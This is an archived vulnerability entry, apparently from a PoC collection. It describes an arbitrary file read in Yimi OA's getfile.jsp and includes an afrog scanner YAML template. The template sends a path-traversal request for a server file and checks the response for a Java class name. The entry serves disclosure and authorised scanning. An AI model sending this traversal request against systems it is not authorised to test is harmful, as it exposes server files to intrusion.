---
title: 'yimi-oa-getfile-file-read: 一米OA getfile.jsp 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: yimi-oa
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yimi-oa-getfile-file-read.yaml
biupoc_url: https://poc.biu.life/ti/ikk9BJSs2x14htkg1IfTyPuGK6DAmFZjHzEwW3uvCi9ofY5VfRrdQdFz-WUj3bGcUaLCj_RTAlUytGCXNM0kXtKxnx155gURafrT6YRBc-REh3gftaBqvSYy
references:
- https://github.com/J1ezds/Vulnerability-Wiki-page/blob/main/oa/%E4%B8%80%E7%B1%B3OA-getfile.jsp-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2022-3538.html
---

# yimi-oa-getfile-file-read: 一米OA getfile.jsp 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ikk9BJSs2x14htkg1IfTyPuGK6DAmFZjHzEwW3uvCi9ofY5VfRrdQdFz-WUj3bGcUaLCj_RTAlUytGCXNM0kXtKxnx155gURafrT6YRBc-REh3gftaBqvSYy) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：yimi-oa
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

一米OA getfile.jsp文件过滤不足，导致任意文件读取漏洞app="一米OA"

## PoC

```yaml
id: yimi-oa-getfile-file-read

info:
  name: 一米OA getfile.jsp 任意文件读取漏洞
  author: zan8in
  severity: high
  description: |
    一米OA getfile.jsp文件过滤不足，导致任意文件读取漏洞
    app="一米OA"
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E4%B8%80%E7%B1%B3OA/%E4%B8%80%E7%B1%B3OA%20getfile.jsp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
  
rules:
  r0:
    request:
      method: GET
      path: /public/getfile.jsp?user=1&prop=activex&filename=../public/getfile&extname=jsp 
    expression: response.status == 200 && response.body.bcontains(b'"com.redmoon.oa.pvg.Privilege"')
expression: r0()
```

独立文件：[`pocs/2025/2025_yimi-oa-getfile-file-read-一米oa-getfile-jsp-任意文件读取漏洞.yaml`](../../pocs/2025/2025_yimi-oa-getfile-file-read-一米oa-getfile-jsp-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yimi-oa-getfile-file-read.yaml
- https://github.com/J1ezds/Vulnerability-Wiki-page/blob/main/oa/%E4%B8%80%E7%B1%B3OA-getfile.jsp-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2022-3538.html
